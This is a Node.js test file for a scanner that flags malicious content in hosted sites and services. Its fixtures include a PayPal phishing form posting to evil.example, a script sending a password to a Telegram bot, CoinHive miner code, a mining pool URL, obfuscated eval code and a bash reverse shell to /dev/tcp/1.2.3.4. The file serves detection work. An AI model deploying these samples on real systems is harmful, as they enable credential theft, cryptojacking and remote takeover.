import { test } from 'node:test'
import assert from 'node:assert/strict'
import { mkdtemp, writeFile, mkdir, rm } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { scanDirectory, phishingScore, binaryKind, toSecurityEvents } from '../worker/content-scan.mjs'

async function site(files) {
  const dir = await mkdtemp(join(tmpdir(), 'scan-'))
  for (const [path, content] of Object.entries(files)) {
    const full = join(dir, path)
    await mkdir(join(full, '..'), { recursive: true })
    await writeFile(full, content)
  }
  return dir
}
const rules = (result) => result.findings.map((finding) => finding.rule).sort()

const PAYPAL = `<html><head><title>PayPal - Log in to your account</title></head><body><h1>Your account has been limited</h1>
<p>Unusual activity detected. Please verify your identity.</p><form action="https://evil.example/collect.php" method="post"><input name="email"><input type="password" name="p"><button>Log in</button></form></body></html>`
const LOGIN = `<html><head><title>My app - Sign in</title></head><body><form action="/login" method="post"><input name="email"><input type="password" name="p"><button>Sign in</button></form></body></html>`

test('a phishing page is recognised, a normal login page is not', () => {
  const phish = phishingScore(PAYPAL)
  assert.ok(phish.score >= 7, `score ${phish.score}`)
  assert.ok(phish.reasons.some((reason) => reason.includes('paypal')))
  assert.equal(phishingScore(LOGIN).score, 4, 'a password field alone is not suspicious')
  assert.equal(phishingScore('<html><title>PayPal fan page</title><body>I like paypal paypal paypal</body></html>').score, 0, 'a brand name without a login form is nothing')
  const telegram = phishingScore(`<title>Sign in</title><input type="password"><script>fetch("https://api.telegram.org/bot123:abc/sendMessage?text="+p)</script>`)
  assert.ok(telegram.score >= 6, 'sending the password to a Telegram bot is the classic exfiltration')
  const contact = phishingScore(`<html><head><title>KMM Service — électricité</title>
<link rel="preconnect" href="https://fonts.googleapis.com">
<link href="https://fonts.googleapis.com/css2?family=Inter" rel="stylesheet">
<script async src="https://www.googletagmanager.com/gtag/js?id=G-1"></script></head><body>
<form action="https://formspree.io/f/xaeweyoe" method="POST"><input name="nom"><input name="telephone" type="tel"><textarea name="message"></textarea></form>
</body></html>`)
  assert.ok(contact.score < 5, `an ordinary contact form posting to Formspree, with Google Fonts/Analytics boilerplate, is not phishing (score ${contact.score})`)
})

test('sites: miners, phishing, executables, redirectors, obfuscation', async () => {
  const dir = await site({
    'index.html': '<html><title>Home</title><body>hello</body></html>',
    'login/index.html': PAYPAL,
    'js/m.js': 'var m = new CoinHive.Anonymous("KEY"); m.start();',
    'dl/setup.exe': 'MZ\x90\x00 fake installer',
    'img/photo.jpg': Buffer.concat([Buffer.from([0x4d, 0x5a, 0x90, 0x00]), Buffer.from('disguised')]),
    'go/index.html': '<meta http-equiv="refresh" content="0;url=https://elsewhere.example/landing">',
    'o.js': 'eval(atob("' + 'QUJD'.repeat(10) + '")); document.write(unescape("%3Cb%3E"))',
    'node_modules/pkg/index.js': 'new CoinHive.Anonymous("x")',
  })
  try {
    const result = await scanDirectory(dir, { mode: 'site' })
    assert.deepEqual(rules(result), ['disguised-binary', 'executable', 'miner', 'obfuscated', 'phishing', 'redirector'])
    const by = Object.fromEntries(result.findings.map((finding) => [finding.rule, finding]))
    assert.equal(by.miner.severity, 'high')
    assert.deepEqual(by.miner.files, ['js/m.js'], 'node_modules is skipped')
    assert.equal(by.phishing.severity, 'high')
    assert.deepEqual(by.phishing.files, ['login/index.html'])
    assert.equal(by['disguised-binary'].files[0], 'img/photo.jpg')
    assert.equal(by.executable.files[0], 'dl/setup.exe')
    const events = toSecurityEvents({ id: 'p1', name: 'shop', ownerId: 'u1' }, result)
    assert.equal(events.length, 6)
    assert.ok(events.every((event) => event.source === 'content' && event.fingerprint.endsWith(':p1:site') && event.subject === 'shop'))
    assert.ok(events.find((event) => event.kind === 'content.phishing').title.includes('“shop”'))
  } finally { await rm(dir, { recursive: true, force: true }) }
})

test('a clean site has no finding', async () => {
  const dir = await site({ 'index.html': LOGIN, 'style.css': 'body{color:red}', 'app.js': 'console.log("hi")', 'img/a.png': Buffer.from([0x89, 0x50, 0x4e, 0x47]), 'font.wasm': Buffer.from([0, 0x61, 0x73, 0x6d]) })
  try { assert.deepEqual((await scanDirectory(dir)).findings, []) } finally { await rm(dir, { recursive: true, force: true }) }
})

test('services: miner binaries and scripts, reverse shells, attack tools', async () => {
  const dir = await site({
    'server.js': 'require("http").createServer(()=>{}).listen(process.env.PORT)',
    'bin/worker': Buffer.concat([Buffer.from([0x7f, 0x45, 0x4c, 0x46]), Buffer.from('....stratum+tcp://pool.minexmr.com:4444....')]),
    'util/rs.py': 'import os\nos.system("bash -i >& /dev/tcp/1.2.3.4/4444 0>&1")',
    'tools/flood.py': '# UDP flood ddos tool\nimport socket',
    'node_modules/x/index.js': 'bash -i >& /dev/tcp/1.2.3.4/4444',
  })
  try {
    const result = await scanDirectory(dir, { mode: 'service' })
    assert.deepEqual(rules(result), ['attack-tool', 'miner', 'reverse-shell'])
    assert.equal(result.findings.find((finding) => finding.rule === 'miner').files[0], 'bin/worker')
  } finally { await rm(dir, { recursive: true, force: true }) }
})

test('limits: a huge tree is bounded', async () => {
  const files = {}
  for (let i = 0; i < 60; i++) files[`f${i}.txt`] = 'x'
  const dir = await site(files)
  try {
    const result = await scanDirectory(dir, { maxFiles: 20 })
    assert.equal(result.scanned, 20)
    assert.ok(result.skipped > 0)
  } finally { await rm(dir, { recursive: true, force: true }) }
})

test('binary kinds', () => {
  assert.equal(binaryKind(Buffer.from([0x7f, 0x45, 0x4c, 0x46])), 'ELF')
  assert.equal(binaryKind(Buffer.from([0x4d, 0x5a])), 'Windows PE')
  assert.equal(binaryKind(Buffer.from('<html>')), '')
})
